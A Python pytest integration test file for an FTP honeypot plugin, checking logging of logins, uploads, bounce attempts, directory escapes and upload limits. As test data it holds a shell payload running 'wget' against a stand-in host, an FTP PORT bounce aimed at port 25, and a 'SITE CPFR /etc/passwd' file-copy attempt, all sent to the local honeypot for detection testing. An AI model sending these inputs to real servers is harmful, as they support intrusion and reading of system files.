import asyncio
import contextlib
import ftplib
import hashlib
import io
from typing import Any

import pytest

from honeypot.plugins.base import InteractionLevel
from honeypot.telemetry.events import EventType
from tests.helpers import free_port
from tests.integration.conftest import PluginStarter, RunningPlugin


def passive_range() -> list[int]:
    port = free_port()
    return [port, port]


@pytest.fixture
async def ftp(start_plugin: PluginStarter) -> RunningPlugin:
    return await start_plugin("ftp", {"failure_delay_seconds": 0, "passive_ports": passive_range()})


def client(port: int) -> ftplib.FTP:
    connection = ftplib.FTP()  # noqa: S321 - the honeypot under test speaks FTP
    connection.connect("127.0.0.1", port, timeout=5)
    return connection


async def in_thread(function: Any, *args: Any) -> Any:
    return await asyncio.to_thread(function, *args)


async def test_greeting_and_anonymous_upload(ftp: RunningPlugin) -> None:
    payload = b"#!/bin/sh\nwget http://203.0.113.5/x\n"

    def session() -> tuple[str, list[str], bytes]:
        connection = client(ftp.port())
        welcome = connection.getwelcome()
        connection.login("anonymous", "guest@example.com")
        connection.storbinary("STOR drop.sh", io.BytesIO(payload[:10]))
        connection.storbinary("APPE drop.sh", io.BytesIO(payload[10:]))
        names = connection.nlst()
        received = io.BytesIO()
        connection.retrbinary("RETR drop.sh", received.write)
        connection.quit()
        return welcome, names, received.getvalue()

    welcome, names, received = await in_thread(session)
    assert welcome == "220 (vsFTPd 3.0.3)"
    assert names == ["drop.sh"]
    assert received == payload
    await ftp.flush()
    (attempt,) = ftp.events(EventType.AUTHENTICATION_ATTEMPT)
    assert attempt.data["username"] == "anonymous"
    assert attempt.data["password"] == "guest@example.com"
    first, second = ftp.events(EventType.FILE_UPLOADED)
    assert first.data["filename"] == "/drop.sh"
    assert first.data["sha256"] == hashlib.sha256(payload[:10]).hexdigest()
    assert second.data["size"] == len(payload) - 10
    (download,) = ftp.events(EventType.FILE_DOWNLOADED)
    assert download.data["sha256"] == hashlib.sha256(payload).hexdigest()
    commands = [event.data["command"] for event in ftp.events(EventType.COMMAND_EXECUTED)]
    assert "STOR drop.sh" in commands
    assert "APPE drop.sh" in commands
    assert not any(command.startswith("PASS") for command in commands)
    (started,) = ftp.events(EventType.SESSION_STARTED)
    assert started.data["interaction_level"] == InteractionLevel.SYSTEM


async def test_failed_login_is_recorded(ftp: RunningPlugin) -> None:
    def session() -> str:
        connection = client(ftp.port())
        try:
            connection.login("admin", "admin123")
        except ftplib.error_perm as error:
            return str(error)
        finally:
            connection.close()
        return ""

    assert await in_thread(session) == "530 Login incorrect."
    await ftp.flush()
    (attempt,) = ftp.events(EventType.AUTHENTICATION_ATTEMPT)
    assert (attempt.data["username"], attempt.data["password"]) == ("admin", "admin123")
    assert not ftp.events(EventType.AUTHENTICATION_SUCCESS)


async def test_commands_require_login(ftp: RunningPlugin) -> None:
    def session() -> str:
        connection = client(ftp.port())
        try:
            return connection.sendcmd("PWD")
        except ftplib.error_perm as error:
            return str(error)
        finally:
            connection.close()

    assert await in_thread(session) == "530 Please login with USER and PASS."


async def test_active_mode_is_refused_and_bounce_is_recorded(ftp: RunningPlugin) -> None:
    def session() -> list[str]:
        connection = client(ftp.port())
        connection.login("anonymous", "x")
        replies = []
        for command in ("PORT 127,0,0,1,4,1", "PORT 198,51,100,7,0,25"):
            try:
                replies.append(connection.sendcmd(command))
            except ftplib.error_perm as error:
                replies.append(str(error))
        connection.quit()
        return replies

    assert await in_thread(session) == ["500 Illegal PORT command."] * 2
    await ftp.flush()
    (bounce,) = ftp.events(EventType.EXPLOIT_ATTEMPT)
    assert bounce.data["rule_id"] == "ftp-port-third-party"
    assert bounce.data["evidence"] == "198,51,100,7,0,25"


async def test_anonymous_users_are_kept_in_their_root(ftp: RunningPlugin) -> None:
    def session() -> tuple[str, str]:
        connection = client(ftp.port())
        try:
            connection.login("anonymous", "x")
            connection.cwd("../..")
            where = connection.pwd()
            try:
                connection.cwd("/etc")
            except ftplib.error_perm as error:
                refused = str(error)
            else:
                refused = ""
            connection.quit()
        finally:
            connection.close()
        return where, refused

    assert await in_thread(session) == ("/", "550 Failed to change directory.")


async def test_user_login_sees_the_system(start_plugin: PluginStarter) -> None:
    running = await start_plugin(
        "ftp",
        {
            "failure_delay_seconds": 0,
            "passive_ports": passive_range(),
            "credentials": [{"username": "ubuntu", "password": "ubuntu"}],
        },
    )

    def session() -> tuple[str, str]:
        connection = client(running.port())
        connection.login("ubuntu", "ubuntu")
        where = connection.pwd()
        lines: list[str] = []
        connection.retrlines("LIST /etc", lines.append)
        connection.quit()
        return where, "\n".join(lines)

    where, listing = await in_thread(session)
    assert where == "/home/ubuntu"
    assert " passwd\n" in listing + "\n" or listing.endswith(" passwd")


async def test_site_cpfr_is_recorded(ftp: RunningPlugin) -> None:
    def session() -> None:
        connection = client(ftp.port())
        connection.login("anonymous", "x")
        with pytest.raises(ftplib.error_perm):
            connection.sendcmd("SITE CPFR /etc/passwd")
        connection.quit()

    await in_thread(session)
    await ftp.flush()
    (attempt,) = ftp.events(EventType.EXPLOIT_ATTEMPT)
    assert attempt.data["rule_id"] == "ftp-site-cpfr-cpto"


async def test_upload_limit(start_plugin: PluginStarter) -> None:
    running = await start_plugin(
        "ftp", {"passive_ports": passive_range(), "max_upload_bytes": 1024}
    )

    def session() -> str:
        connection = client(running.port())
        try:
            connection.login("anonymous", "x")
            try:
                # The server stops reading once the limit is reached. That breaks the
                # transfer, unless the client has already sent everything.
                with contextlib.suppress(OSError):
                    connection.storbinary("STOR big.bin", io.BytesIO(b"x" * 1_000_000))
                return connection.getresp()
            except ftplib.error_perm as error:
                return str(error)
        finally:
            connection.close()

    assert (await in_thread(session)).startswith("552")
    await running.flush()
    (upload,) = running.events(EventType.FILE_UPLOADED)
    assert upload.data["truncated"] is True
